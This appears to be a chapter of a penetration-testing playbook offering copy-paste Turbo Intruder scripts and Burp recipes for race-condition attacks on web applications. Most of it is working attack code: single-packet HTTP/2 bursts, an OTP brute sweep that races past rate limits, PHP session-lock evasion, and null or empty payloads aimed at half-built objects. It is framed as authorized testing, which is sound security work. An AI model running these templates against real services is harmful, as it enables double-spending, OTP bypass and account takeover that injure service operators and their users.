# Payloads & Tooling — Copy-Paste Race Templates

Ready-to-run Turbo Intruder templates, Burp parallel-group recipes, and the tool list.
Keep PoCs scoped and safe — see `06` for the live-target rules. Legend: `‹…›` placeholder
· `▸` · `⚑` · `★`. **Every template mutates live state; use a throwaway/own account and
the smallest burst that proves the bug.**

---

## 1. Turbo Intruder — single-packet race (HTTP/2) ★

The workhorse. Save as a Turbo Intruder script, point it at the target request. Replace
`range(20)` with the smallest count that fires once you've confirmed it.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)          # HTTP/2 single-packet
    for i in range(20):
        engine.queue(target.req, gate='race1')           # gate withholds final frame
    engine.openGate('race1')                             # release all together

def handleResponse(req, interesting):
    table.add(req)                                       # negative ts = static/early-return
```

## 2. Turbo Intruder — HTTP/1.1 last-byte sync

When the target won't do HTTP/2:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           engine=Engine.THREADED)        # last-byte sync
    for i in range(20):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

## 3. Turbo Intruder — OTP / brute sweep (different body per request) ★

Race the rate limit while sweeping candidate codes. Put `%s` where the code goes in the
request template; supply a wordlist (e.g. `0000`–`0099` per batch), one code per gated
request, all released together.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    for code in wordlists.clipboard:                      # e.g. 20–30 candidate codes
        engine.queue(target.req, code, gate='otp')        # target.req contains %s
    engine.openGate('otp')

def handleResponse(req, interesting):
    if req.status != 401 and req.status != 429:           # anything that isn't a reject
        table.add(req)
```
⚑ Keep each batch ≤ the single-packet capacity (~20–30). Loop batches to cover a larger
space; stop at the proof ceiling (one accepted code is enough).

## 4. Turbo Intruder — distinct session per request (PHP session-lock evasion) ★

Defeat PHP's per-`PHPSESSID` serialization by varying the cookie so requests aren't
locked against each other. Supply a wordlist of valid session cookies (or tokens).

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    for sess in wordlists.clipboard:                      # one session per request
        req = target.req.replace('SESSION_PLACEHOLDER', sess)
        engine.queue(req, gate='race1')
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

## 5. Turbo Intruder — retry loop (make a 2-request PoC reliable)

After minimizing to 2 requests, retry many attempts and count wins:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    for attempt in range(50):                             # 50 race attempts
        for i in range(2):                                # minimized 2-request burst
            engine.queue(target.req, gate='a%d' % attempt)
        engine.openGate('a%d' % attempt)

def handleResponse(req, interesting):
    table.add(req)
```

## 6. Turbo Intruder — multi-endpoint (two different requests, aligned)

Queue two distinct requests on one gate. For alignment, warm first (§A6) or lean on a
server-side rate-limit delay (§A7); you cannot add client delay to a single-packet burst.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2)
    reqA = '''POST /endpoint-a HTTP/2\r\nHost: ‹HOST›\r\n...\r\n\r\n‹bodyA›'''
    reqB = '''POST /endpoint-b HTTP/2\r\nHost: ‹HOST›\r\n...\r\n\r\n‹bodyB›'''
    engine.queue(reqA, gate='m')
    engine.queue(reqB, gate='m')
    engine.openGate('m')

def handleResponse(req, interesting):
    table.add(req)
```

## 7. Partial-construction payload values

Send values that *match an uninitialized field* against a half-built object (§E3):

```json
{"password": null}
{"password": []}
{"password": ""}
{"username":"‹victim›","password":null}
```
Pair with a race that hits the object between `INSERT` and the field's `UPDATE`.

---

## 8. Burp Repeater parallel-group recipe (no code)

1. Send N copies of the request to Repeater (or N variants with different bodies).
2. Select tabs → **Add tabs to group**.
3. **Send group in sequence (separate connections)** → record the baseline.
4. (Optional) **Send group in sequence (single connection)** a few times → warm.
5. **Send group in parallel** → Burp auto-picks single-packet / last-byte sync.
6. Diff responses *and* check the side effect (balance, rows, emails).

Burp Pro: the **"Trigger race conditions"** custom action (bambda) does the parallel
send in one click over a selection.

---

## 9. Tooling

### Send / synchronize
- **Burp Repeater** — *send group in parallel* (single-packet on HTTP/2, last-byte on
  HTTP/1), *send group in sequence (single/separate connection)* for baseline/warming.
- **Turbo Intruder** (Burp extension) — scripted single-packet (`Engine.BURP2`) and
  last-byte (`Engine.THREADED`) with the `gate`/`openGate` primitive; templates
  `race-single-packet-attack.py`, `email-link-extraction.py`.
- **Burp Collaborator** — capture confirmation emails / OOB side-effects for
  second-order and deferred races.
- **Wireshark** — verify the burst actually left as a single TCP packet.

### Raw / low-level HTTP/2
- **`h2spacex`** (Python, nii-engineering) — single-packet attack over raw HTTP/2 from
  scripts outside Burp.
- **`h2time`** / Timeless-Timing-Attacks tooling — the research-grade HTTP/2
  single-packet primitive.
- **`curl --http2`** / Go `net/http2` — can be driven to approximate single-packet
  sync when you need a standalone PoC script.
- **`sanic`/custom Go HTTP/2 client** — Kettle suggests a Go HTTP/2 stack as a base for
  bespoke implementations.

### Support
- **Burp Intruder / `ffuf`** — generating candidate wordlists (OTP ranges, sessions).
- **Proxy history + a crawler** — mapping the race-prone surface (`02`/`08`).

### Payload / reference sources
- PortSwigger [Smashing the state machine](https://portswigger.net/research/smashing-the-state-machine)
  + [Web Security Academy race-conditions](https://portswigger.net/web-security/race-conditions)
  + [Black Hat USA 2023 slides](https://i.blackhat.com/BH-US-23/Presentations/US-23-Kettle-Smashing-the-state-machine.pdf).
- **PayloadsAllTheThings** — *Race Condition* section.
- **HackTricks** — web race-condition page (single-packet, Turbo Intruder, scenarios).
- **HackerOne Hacktivity** — race-condition disclosures (gift-card multi-redeem, transfer
  double-spend) for pattern ideas.

---

## 10. Quick field cheat-sheet

```
HTTP/2 target ............ Turbo §1 (Engine.BURP2) | Burp "send group in parallel"
HTTP/1 only .............. Turbo §2 (Engine.THREADED) | Burp parallel (auto last-byte)
Different body/request ... Turbo §3 (OTP sweep) / §6 (multi-endpoint)
PHP "looks fixed" ........ Turbo §4 (distinct session per request)
Make PoC reliable ........ Turbo §5 (retry loop) → report success rate
Half-built object ........ §7 null/[]/"" payloads + race the construction window
Always first ............. baseline in SEQUENCE, then parallel (§8 steps 3→5)
```
